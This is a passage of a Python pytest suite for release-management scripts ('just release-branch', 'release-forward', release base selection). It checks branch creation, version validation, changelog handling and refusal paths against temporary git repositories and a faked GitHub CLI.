    assert out.returncode == 1
    assert out.stdout == ""


@needs_tools
def test_a_base_is_never_from_before_the_last_release_came_to_main(cut: Cut) -> None:
    """The commits before it carry a version the releases have passed."""
    repo = cut.repo
    old = cut.nightly(1, 3, "success", "02T03:00:00")
    repo.git("tag", "v1.0.0", cut.commits[3])
    out = cut.base(old)
    assert out.returncode == 1
    assert "main still carries 1.0.0.dev0" in out.stderr
    assert "just release-forward 1.0.0" in out.stderr
    # main moved on to 1.0.1.dev0: only commits from there on can be a base.
    forward = repo.commit("chore: start 1.0.1.dev0", version="1.0.1.dev0")
    repo.git("push", "-qf", "origin", "main")
    repo.git("fetch", "-q", "origin")
    out = cut.base(old)
    assert out.returncode == 1
    assert "no commit of main since the last release (1.0.0) has a green nightly" in out.stderr
    cut.commits.append(forward)
    out = cut.base(old, cut.nightly(2, 4, "success", "03T03:00:00"))
    assert out.stdout.strip() == forward


@needs_tools
def test_a_named_base_is_checked_and_not_searched_for(cut: Cut) -> None:
    runs = (
        cut.nightly(1, 1, "success", "02T03:00:00"),
        cut.nightly(2, 3, "success", "03T03:00:00"),
    )
    out = cut.base(*runs, commit_sha=cut.commits[1])
    assert out.returncode == 0, out.stderr
    assert out.stdout.strip() == cut.commits[1]
    out = cut.base(*runs, commit_sha=cut.commits[2])
    assert out.returncode == 1
    assert "did not succeed, or there is none" in out.stderr
    # A commit that is not on main, green nightly or not.
    repo = cut.repo
    repo.git("switch", "-qc", "side", cut.commits[1])
    repo.write("daemon/src/agentconnect/side.py", "x = 0\n")
    side = repo.commit("feat: never merged")
    repo.git("switch", "-q", "main")
    green = run_of(3, side, "success", "04T03:00:00", tree=cut.tree(side))
    out = cut.base(*runs, green, commit_sha=side)
    assert out.returncode == 1
    assert "is not among the last" in out.stderr


@needs_tools
def test_a_base_that_cant_ask_github_fails(cut: Cut) -> None:
    out = subprocess.run(
        [sys.executable, "scripts/release_base.py"],
        cwd=cut.repo.work,
        env=fake_gh(cut.tmp, {}),
        capture_output=True,
        text=True,
        check=False,
    )
    assert out.returncode == 1
    assert out.stdout == ""


# -- just release-branch -------------------------------------------------------


@needs_tools
def test_release_branch_makes_the_branch_on_github_and_one_here_for_the_pr(cut: Cut) -> None:
    before = cut.repo.git("rev-parse", "--abbrev-ref", "HEAD")
    out = cut.branch(cut.nightly(1, 2, "success", "02T03:00:00"))
    assert out.returncode == 0, out.stderr
    base = cut.commits[2]
    assert cut.on_origin("refs/heads/release/1.0.0") == base
    assert cut.repo.git("rev-parse", "refs/heads/release-prep/1.0.0") == base
    assert cut.repo.git("rev-parse", "refs/remotes/origin/release/1.0.0") == base
    assert cut.writes() == [
        "api -X POST repos/{owner}/{repo}/git/refs "
        f"-f ref=refs/heads/release/1.0.0 -f sha={base}"
    ]
    # Nothing is checked out or changed, and the next steps are spelled out.
    assert cut.repo.git("rev-parse", "--abbrev-ref", "HEAD") == before
    assert cut.repo.git("status", "--porcelain") == ""
    for step in (
        "just set-version 1.0.0",
        "just changelog-cut 1.0.0",
        "'chore: release 1.0.0'",
        # With the label: no batch takes a release PR, so its own run has macOS.
        "just pr macos ",
        "just release-tag 1.0.0",
        "just release-forward 1.0.0",
    ):
        assert step in out.stdout
    # What it made is what the tag will want: a commit of main.
    assert base in cut.repo.git("rev-list", "--first-parent", "origin/main").split()


@needs_tools
def test_release_branch_takes_a_named_commit(cut: Cut) -> None:
    runs = (
        cut.nightly(1, 1, "success", "02T03:00:00"),
        cut.nightly(2, 3, "success", "03T03:00:00"),
    )
    out = cut.branch(*runs, args=("1.0.0", cut.commits[1]))
    assert out.returncode == 0, out.stderr
    assert cut.on_origin("refs/heads/release/1.0.0") == cut.commits[1]


def _nothing_was_made(cut: Cut) -> None:
    assert cut.on_origin("refs/heads/release/1.0.0") == ""
    assert cut.writes() == []
    assert "release-prep" not in cut.repo.git("branch", "--list")


@needs_tools
def test_release_branch_without_a_green_nightly_makes_nothing(cut: Cut) -> None:
    out = cut.branch(cut.nightly(1, 3, "failure", "02T03:00:00"))
    assert out.returncode == 1
    assert "no commit of main can be the release's base" in out.stderr
    _nothing_was_made(cut)
    named = cut.branch(args=("1.0.0", cut.commits[3]))
    assert named.returncode == 1
    assert "can't be the release's base" in named.stderr
    _nothing_was_made(cut)


@needs_tools
@pytest.mark.parametrize(
    "version", ["v1.0.0", "1.0", "1.0.0.dev0", "1.0.0/x", "../main", "1.0.0 ", "1.0.0-rc1"]
)
def test_release_branch_refuses_a_version_no_branch_can_name(cut: Cut, version: str) -> None:
    out = cut.branch(cut.nightly(1, 3, "success", "02T03:00:00"), args=(version,))
    assert out.returncode == 1
    _nothing_was_made(cut)


@needs_tools
def test_release_branch_refuses_a_version_that_is_released_or_under_way(cut: Cut) -> None:
    green = cut.nightly(1, 3, "success", "02T03:00:00")
    out = cut.branch(green, args=("0.9.0",))
    assert out.returncode == 1
    assert "0.9.0 is released: the tag v0.9.0 exists" in out.stderr
    assert cut.on_origin("refs/heads/release/0.9.0") == ""
    # A tag that is on origin only.
    cut.repo.git("push", "-q", "origin", f"{cut.commits[0]}:refs/tags/v1.0.0")
    out = cut.branch(green)
    assert out.returncode == 1
    assert "1.0.0 is released: the tag v1.0.0 exists" in out.stderr
    _nothing_was_made(cut)
    cut.repo.git("push", "-q", "origin", ":refs/tags/v1.0.0")
    cut.repo.git("tag", "-d", "v1.0.0")
    # Made once, never moved.
    assert cut.branch(green).returncode == 0
    made = cut.on_origin("refs/heads/release/1.0.0")
    cut.repo.git("branch", "-qD", "release-prep/1.0.0")
    again = cut.branch(cut.nightly(2, 1, "success", "03T03:00:00"), args=("1.0.0", cut.commits[1]))
    assert again.returncode == 1
    assert "release/1.0.0 exists on origin" in again.stderr
    assert cut.on_origin("refs/heads/release/1.0.0") == made
    assert len(cut.writes()) == 1


@needs_tools
def test_release_branch_leaves_nothing_here_when_github_refuses(cut: Cut) -> None:
    out = cut.branch(cut.nightly(1, 3, "success", "02T03:00:00"), FAKE_POST_FAIL="1")
    assert out.returncode == 1
    assert "GitHub did not make release/1.0.0" in out.stderr
    assert cut.on_origin("refs/heads/release/1.0.0") == ""
    assert "release-prep" not in cut.repo.git("branch", "--list")


@needs_tools
def test_release_branch_wont_reuse_a_leftover_branch_for_the_pr(cut: Cut) -> None:
    cut.repo.git("branch", "release-prep/1.0.0", cut.commits[0])
    out = cut.branch(cut.nightly(1, 3, "success", "02T03:00:00"))
    assert out.returncode == 1
    assert "the branch release-prep/1.0.0 exists here" in out.stderr
    assert cut.on_origin("refs/heads/release/1.0.0") == ""
    assert cut.writes() == []


@needs_tools
def test_a_release_cut_this_way_is_one_release_tag_takes(cut: Cut) -> None:
    """The branch, then the release commit on it as the release PR's squash
    leaves it, then the tag: main has moved on meanwhile."""
    repo = cut.repo
    assert cut.branch(cut.nightly(1, 2, "success", "02T03:00:00")).returncode == 0
    repo.git("switch", "-qc", "release/1.0.0", "release-prep/1.0.0")
    repo.release_edits()
    repo.head = repo.commit("chore: release 1.0.0 (#12)")
    repo.base = cut.commits[2]
    repo.git("push", "-qf", "origin", "release/1.0.0")
    repo.git("fetch", "-q", "origin")
    out = repo.tag()
    assert out.returncode == 0, out.stderr
    assert f"object {repo.head}" in repo.git("cat-file", "tag", "v1.0.0")
    # What ships is the base's code and a release's own files, nothing after it.
    shipped = repo.git("ls-tree", "-r", "--name-only", repo.head).split()
    assert "daemon/src/agentconnect/m2.py" in shipped
    assert "daemon/src/agentconnect/m3.py" not in shipped


# -- just release-forward ------------------------------------------------------


class Forward:
    """A release that is out: `release/1.0.0` is tagged v1.0.0, and main, still
    at 1.0.0.dev0, has gone on. A new branch at origin/main is checked out."""

    def __init__(self, tmp_path: Path) -> None:
        self.tmp = tmp_path
        self.repo = Checkout(tmp_path)
        repo = self.repo
        repo.git("tag", "v1.0.0", repo.head)
        repo.git("push", "-q", "origin", "v1.0.0")
        repo.git("switch", "-q", "main")
        repo.write("changelog.d/b.fixed.md", "- b, merged after the release was cut\n")
        repo.write("daemon/src/agentconnect/later.py", "x = 1\n")
        repo.commit("fix: merged after the release was cut")
        repo.push()
        repo.git("switch", "-qc", "chore/forward", "origin/main")
        just = tmp_path / "bin" / "just"
        just.parent.mkdir(exist_ok=True)
        just.write_text(
            '#!/bin/sh\necho "just $*" >>"$JUST_LOG"\n[ -z "${JUST_FAIL:-}" ] || exit 1\n',
            encoding="utf-8",
        )
        just.chmod(0o755)

    def run(self, version: str = "1.0.0", **extra: str) -> subprocess.CompletedProcess[str]:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        env |= {
            "PATH": f"{self.tmp / 'bin'}{os.pathsep}{os.environ['PATH']}",
            "GIT_CONFIG_GLOBAL": os.devnull,
            "GIT_CONFIG_NOSYSTEM": "1",
            "JUST_LOG": str(self.tmp / "just.log"),
            **extra,
        }
        return subprocess.run(
            ["bash", "scripts/release-forward.sh", version],
            cwd=self.repo.work,
            env=env,
            capture_output=True,
            text=True,
            check=False,
        )

    def read(self, rel: str) -> str:
        return (self.repo.work / rel).read_text(encoding="utf-8")

    def untouched(self) -> None:
        assert self.repo.git("status", "--porcelain") == ""
        assert self.repo.git("rev-parse", "HEAD") == self.repo.git("rev-parse", "origin/main")
        assert not (self.repo.work / "docs" / "releases" / "1.0.0.md").exists()

    def post_release(self) -> subprocess.CompletedProcess[str]:
        """The nightly's check that main was moved on after the last release."""
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        env |= {"GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"}
        return subprocess.run(
            [sys.executable, "scripts/check_version.py", "--post-release"],
            cwd=self.repo.work,
            env=env,
            capture_output=True,
            text=True,
            check=False,
        )


@pytest.fixture
def forward(tmp_path: Path) -> Forward:
    return Forward(tmp_path)


@needs_tools
def test_release_forward_brings_the_release_to_main_and_moves_it_on(forward: Forward) -> None:
    repo = forward.repo
    before = repo.git("rev-parse", "HEAD")
    out = forward.run()
    assert out.returncode == 0, out.stderr
    # The release's section, in main's changelog.
    assert forward.read("CHANGELOG.md") == RELEASED_CHANGELOG.format(notes="- notes")
    # The fragment it shipped is gone; the one merged since stays for the next.
    assert not (repo.work / "changelog.d" / "a.added.md").exists()
    assert forward.read("changelog.d/b.fixed.md").startswith("- b, merged after")
    assert forward.read("changelog.d/README.md") == "The format.\n"
    assert forward.read("docs/releases/1.0.0.md") == "# 1.0.0\n"
    # On to the next development version, with the release as what users install.
    assert repo.version() == "1.0.1.dev0"
    assert 'version = "1.0.1-dev.0"' in forward.read("Cargo.toml")
    assert "uv tool install agentconnect-cli==1.0.0\n" in forward.read("README.md")
    assert "blob/v1.0.0/README.md" in forward.read("daemon/README.md")
    assert (forward.tmp / "just.log").read_text(encoding="utf-8") == "just _lock-versions\n"
    # main's own work since the release was cut is as it was.
    assert forward.read("daemon/src/agentconnect/later.py") == "x = 1\n"
    # Staged, not committed, and it says what to commit.
    assert repo.git("rev-parse", "HEAD") == before
    assert repo.git("diff", "--name-only") == ""
    assert "CHANGELOG.md" in repo.git("diff", "--cached", "--name-only")
    assert "git commit -m 'chore: start 1.0.1.dev0'" in out.stdout
    assert "just pr skip-changelog" in out.stdout


@needs_tools
def test_the_nightly_fails_until_the_release_is_brought_to_main(forward: Forward) -> None:
    before = forward.post_release()
    assert before.returncode == 1
    assert "main carries 1.0.0.dev0, but 1.0.0 is released" in before.stderr
    assert "just release-forward 1.0.0" in before.stderr
    assert forward.run().returncode == 0
    after = forward.post_release()
    assert after.returncode == 0, after.stderr
    assert after.stdout.strip() == "1.0.1.dev0"


@needs_tools
def test_a_shipped_fragment_that_changed_on_main_since_stops_it(forward: Forward) -> None:
    repo = forward.repo
    repo.git("switch", "-q", "main")
    repo.write("changelog.d/a.added.md", "- a, and something the release didn't say\n")
    repo.commit("fix: more to say about a")
    repo.push()
    repo.git("switch", "-qC", "chore/forward", "origin/main")
    out = forward.run()
    assert out.returncode == 1
    assert "shipped in 1.0.0 and have changed on main since: changelog.d/a.added.md" in out.stderr
    forward.untouched()
    assert forward.read("changelog.d/a.added.md").startswith("- a, and something")


@needs_tools
def test_a_changelog_that_doesnt_take_the_section_stops_it(forward: Forward) -> None:
    repo = forward.repo
    repo.git("switch", "-q", "main")
    repo.write("CHANGELOG.md", "# Changelog\n\n## [0.9.1] - 2025-12-20\n\n- edited by hand\n")
    repo.commit("docs: a changelog edited on main")
    repo.push()
    repo.git("switch", "-qC", "chore/forward", "origin/main")
    out = forward.run()
    assert out.returncode == 1
    assert "add the [1.0.0] section of v1.0.0 by hand" in out.stderr
    forward.untouched()
    assert "<<<<<<<" not in forward.read("CHANGELOG.md")


@needs_tools
def test_lock_files_that_cant_be_updated_leave_the_tree_as_it_was(forward: Forward) -> None:
    out = forward.run(JUST_FAIL="1")
    assert out.returncode == 1
    assert "couldn't update the lock files" in out.stderr
    forward.untouched()
    assert (forward.repo.work / "changelog.d" / "a.added.md").exists()
    assert forward.repo.version() == "1.0.0.dev0"


@needs_tools
def test_release_forward_refuses_where_it_would_do_harm(forward: Forward) -> None:
    repo = forward.repo
    assert "1.0.1 is not released: origin has no tag v1.0.1" in forward.run("1.0.1").stderr
    for version in ("v1.0.0", "1.0", "1.0.0.dev0", "../x"):
        assert forward.run(version).returncode == 1
    (repo.work / "untracked.txt").write_text("x\n", encoding="utf-8")
    assert "changes or untracked files" in forward.run().stderr
    (repo.work / "untracked.txt").unlink()
    repo.git("switch", "-q", "main")
    assert "create a branch first" in forward.run().stderr
    repo.git("switch", "-q", "chore/forward")
    repo.git("commit", "-qm", "chore: something else first", "--allow-empty")
    assert "HEAD is not origin/main" in forward.run().stderr
    repo.git("reset", "-q", "--hard", "origin/main")
    forward.untouched()


@needs_tools
def test_release_forward_is_done_once(forward: Forward) -> None:
    repo = forward.repo
    assert forward.run().returncode == 0
    repo.git("commit", "-qm", "chore: start 1.0.1.dev0")
    repo.git("push", "-qf", "origin", "HEAD:main")
    repo.git("fetch", "-q", "origin")
    repo.git("switch", "-qC", "chore/again", "origin/main")
    out = forward.run()
    assert out.returncode == 1
    assert "has a [1.0.0] section already" in out.stderr
    assert repo.git("status", "--porcelain") == ""


@needs_tools
def test_a_tag_whose_commit_isnt_on_a_commit_of_main_is_not_brought_forward(
    forward: Forward,
) -> None:
    repo = forward.repo
    repo.git("switch", "-qc", "side", repo.base)
    repo.write("daemon/src/agentconnect/side.py", "x = 0\n")
    repo.commit("feat: never merged")
    stray = repo.commit("chore: release 2.0.0 (#9)")
    repo.git("tag", "v2.0.0", stray)
    repo.git("push", "-q", "origin", "v2.0.0")
    repo.git("switch", "-q", "chore/forward")
    out = forward.run("2.0.0")
    assert out.returncode == 1
    assert "is not on origin/main" in out.stderr
    forward.untouched()
